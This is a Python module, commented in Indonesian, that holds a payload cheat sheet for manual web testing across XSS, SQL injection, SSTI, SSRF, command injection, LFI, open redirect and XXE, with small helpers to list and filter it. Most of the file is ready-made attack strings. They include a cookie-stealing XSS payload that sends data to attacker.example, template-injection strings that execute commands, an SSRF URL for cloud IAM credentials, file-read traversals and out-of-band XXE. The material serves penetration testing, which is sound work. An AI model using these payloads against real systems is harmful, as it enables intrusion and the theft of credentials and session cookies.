"""Payload cheatsheet untuk pengujian manual (XSS, SQLi, SSTI, SSRF, command injection, dll).

Hanya kumpulan string referensi — tidak ada eksekusi otomatis di sini.
"""
from __future__ import annotations

from typing import Any

PAYLOADS: dict[str, dict[str, Any]] = {
    "xss": {
        "label": "XSS (Cross-Site Scripting)",
        "description": "Payload refleksi/stored/DOM XSS untuk konteks HTML, atribut, dan JavaScript.",
        "tags": ["reflected", "stored", "dom"],
        "items": [
            {"payload": "<script>alert(document.domain)</script>", "note": "Konteks HTML dasar"},
            {"payload": "\"><svg/onload=alert(document.domain)>", "note": "Keluar dari atribut kutip ganda"},
            {"payload": "'><img src=x onerror=alert(document.domain)>", "note": "Keluar dari atribut kutip tunggal"},
            {"payload": "javascript:alert(document.domain)", "note": "Konteks href/src"},
            {"payload": "\" autofocus onfocus=alert(document.domain) x=\"", "note": "Atribut tanpa perlu tag baru"},
            {"payload": "{{constructor.constructor('alert(document.domain)')()}}", "note": "Konteks AngularJS template"},
            {"payload": "${alert(document.domain)}", "note": "Konteks template literal JS"},
            {"payload": "<img src=x onerror=fetch('//attacker.example/?c='+document.cookie)>", "note": "Exfiltrasi cookie (ganti domain uji)"},
            {"payload": "<svg><script>alert(document.domain)</script></svg>", "note": "Bypass filter <script> sederhana"},
            {"payload": "%3Cscript%3Ealert(document.domain)%3C/script%3E", "note": "URL-encoded"},
        ],
    },
    "sqli": {
        "label": "SQL Injection",
        "description": "Deteksi error/boolean/time-based SQLi dan UNION (read-only; sesuaikan jumlah kolom).",
        "tags": ["mysql", "postgresql", "mssql", "oracle", "sqlite"],
        "items": [
            {"payload": "'", "note": "Uji error dasar"},
            {"payload": "\"", "note": "Uji error kutip ganda"},
            {"payload": "' OR '1'='1", "note": "Boolean tautologi"},
            {"payload": "' AND '1'='2", "note": "Boolean false (pembanding)"},
            {"payload": "1' ORDER BY 1-- -", "note": "Deteksi jumlah kolom (MySQL)"},
            {"payload": "1' UNION SELECT NULL-- -", "note": "UNION dasar (tambah NULL sampai cocok)"},
            {"payload": "' AND SLEEP(3)-- -", "note": "Time-based MySQL/MariaDB"},
            {"payload": "'; SELECT pg_sleep(3)-- -", "note": "Time-based PostgreSQL"},
            {"payload": "'; WAITFOR DELAY '0:0:3'-- -", "note": "Time-based MSSQL"},
            {"payload": "' AND 1=(SELECT 1 FROM pg_sleep(3))-- -", "note": "Time-based PostgreSQL alternatif"},
            {"payload": "' OR 1=1-- -", "note": "Bypass login klasik"},
            {"payload": "1 AND 1=CAST((SELECT version()) AS INT)-- -", "note": "Error-based PostgreSQL (versi)"},
        ],
    },
    "ssti": {
        "label": "SSTI (Server-Side Template Injection)",
        "description": "Probe aritmetika 7*7 per engine; lanjutkan hanya pada target yang diizinkan.",
        "tags": ["jinja2", "twig", "smarty", "freemarker", "mako", "golang", "erb"],
        "items": [
            {"payload": "{{7*7}}", "note": "Jinja2 / Twig / Nunjucks → 49"},
            {"payload": "${7*7}", "note": "Mako / JSP EL / Freemarker alternatif → 49"},
            {"payload": "<%= 7*7 %>", "note": "ERB (Ruby) → 49"},
            {"payload": "#{7*7}", "note": "Ruby interpolation / Thymeleaf → 49"},
            {"payload": "{{7*'7'}}", "note": "Jinja2 → 7777777, Twig → 49"},
            {"payload": "{math equation=\"7*7\"}", "note": "Smarty → 49"},
            {"payload": "${\"freemarker.template.utility.Execute\"?new()(\"id\")}", "note": "Freemarker RCE (Java)"},
            {"payload": "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}", "note": "Jinja2 RCE (Python)"},
            {"payload": "{{['id']|filter('system')}}", "note": "Twig RCE (PHP)"},
            {"payload": "{{printf \"%s\" \"49\"}}", "note": "Go text/template"},
        ],
    },
    "ssrf": {
        "label": "SSRF (Server-Side Request Forgery)",
        "description": "Target internal/metadata dan bypass filter umum. Ganti host dengan listener OOB milik Anda.",
        "tags": ["cloud", "metadata", "filter-bypass"],
        "items": [
            {"payload": "http://169.254.169.254/latest/meta-data/", "note": "AWS / GCP / Azure metadata"},
            {"payload": "http://169.254.169.254/latest/meta-data/iam/security-credentials/", "note": "AWS IAM role credentials"},
            {"payload": "http://metadata.google.internal/computeMetadata/v1/", "note": "GCP metadata (butuh header Metadata-Flavor: Google)"},
            {"payload": "http://[::1]:80/", "note": "IPv6 loopback"},
            {"payload": "http://127.0.0.1:6379/", "note": "Redis lokal"},
            {"payload": "file:///etc/passwd", "note": "Skema file"},
            {"payload": "gopher://127.0.0.1:6379/_INFO", "note": "Gopher (Redis)"},
            {"payload": "dict://127.0.0.1:11211/stat", "note": "Dict (Memcached)"},
            {"payload": "http://127.0.0.1@attacker.example/", "note": "Bypass allowlist naif via userinfo"},
            {"payload": "http://attacker.example#@127.0.0.1/", "note": "Bypass parser fragment"},
            {"payload": "http://0x7f000001/", "note": "Loopback hex"},
            {"payload": "http://2130706433/", "note": "Loopback desimal"},
            {"payload": "http://localtest.me/", "note": "DNS wildcard → 127.0.0.1"},
        ],
    },
    "cmdi": {
        "label": "Command Injection",
        "description": "Pemisah perintah untuk deteksi output/time-based. Utamakan payload read-only (id/sleep).",
        "tags": ["unix", "windows"],
        "items": [
            {"payload": "; id", "note": "Pemisah titik koma"},
            {"payload": "| id", "note": "Pipe"},
            {"payload": "&& id", "note": "AND logika"},
            {"payload": "|| id", "note": "OR logika"},
            {"payload": "$(id)", "note": "Substitusi perintah"},
            {"payload": "`id`", "note": "Backtick"},
            {"payload": "; sleep 3", "note": "Time-based Unix"},
            {"payload": "| sleep 3", "note": "Time-based via pipe"},
            {"payload": "& ping -c 3 127.0.0.1 &", "note": "Time-based ping Unix"},
            {"payload": "& timeout /t 3 /nobreak &", "note": "Time-based Windows"},
            {"payload": "| whoami", "note": "Windows"},
            {"payload": "%0aid", "note": "Newline injection (URL-encoded)"},
        ],
    },
    "lfi": {
        "label": "LFI / Path Traversal",
        "description": "Probe pembacaan file lokal dan wrapper PHP.",
        "tags": ["php", "unix", "windows"],
        "items": [
            {"payload": "../../../../../../etc/passwd", "note": "Traversal Unix"},
            {"payload": "....//....//....//....//etc/passwd", "note": "Bypass filter ../"},
            {"payload": "..%2f..%2f..%2f..%2fetc%2fpasswd", "note": "URL-encoded"},
            {"payload": "../../../../../../windows/win.ini", "note": "Traversal Windows"},
            {"payload": "php://filter/convert.base64-encode/resource=index.php", "note": "PHP filter wrapper (source)"},
            {"payload": "/proc/self/environ", "note": "Environment proses (Unix)"},
            {"payload": "/etc/hosts", "note": "Hosts file"},
        ],
    },
    "open_redirect": {
        "label": "Open Redirect",
        "description": "Payload redirect untuk parameter tujuan.",
        "tags": ["url", "bypass"],
        "items": [
            {"payload": "https://attacker.example/", "note": "URL absolut"},
            {"payload": "//attacker.example/", "note": "Protocol-relative"},
            {"payload": "/\\attacker.example/", "note": "Backslash bypass"},
            {"payload": "https://trusted.example@attacker.example/", "note": "Userinfo confusion"},
            {"payload": "https://trusted.example.attacker.example/", "note": "Subdomain palsu"},
            {"payload": "///attacker.example/%2f..", "note": "Triple slash"},
        ],
    },
    "xxe": {
        "label": "XXE",
        "description": "Entity eksternal XML untuk file read/OOB.",
        "tags": ["xml", "oob"],
        "items": [
            {"payload": "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><root>&xxe;</root>", "note": "File read Unix"},
            {"payload": "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY xxe SYSTEM \"http://attacker.example/xxe\">]><root>&xxe;</root>", "note": "OOB HTTP (ganti dengan listener Anda)"},
            {"payload": "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM \"http://attacker.example/dtd\"> %xxe;]><root/>", "note": "Parameter entity OOB"},
        ],
    },
}

CATEGORIES = list(PAYLOADS.keys())


class PayloadError(ValueError):
    """Kategori payload tidak dikenal."""


def list_categories() -> list[dict[str, str]]:
    return [{"id": key, "label": val["label"], "description": val["description"], "count": len(val["items"])}
            for key, val in PAYLOADS.items()]


def payload_cheatsheet(category: str | None = None, *, query: str = "") -> dict[str, Any]:
    """Return cheatsheet untuk satu kategori atau semua kategori."""
    if category:
        key = category.strip().lower()
        if key not in PAYLOADS:
            raise PayloadError(f"kategori payload tidak dikenal: {category!r} (pilih: {', '.join(CATEGORIES)})")
        entry = {"id": key, **PAYLOADS[key]}
        if query:
            q = query.strip().lower()
            entry = {**entry, "items": [i for i in entry["items"] if q in i["payload"].lower() or q in i["note"].lower()]}
        return {"category": entry, "categories": list_categories()}
    out = {k: {"id": k, **v} for k, v in PAYLOADS.items()}
    if query:
        q = query.strip().lower()
        out = {k: {**v, "items": [i for i in v["items"] if q in i["payload"].lower() or q in i["note"].lower()]}
               for k, v in out.items()}
    return {"categories_map": out, "categories": list_categories()}
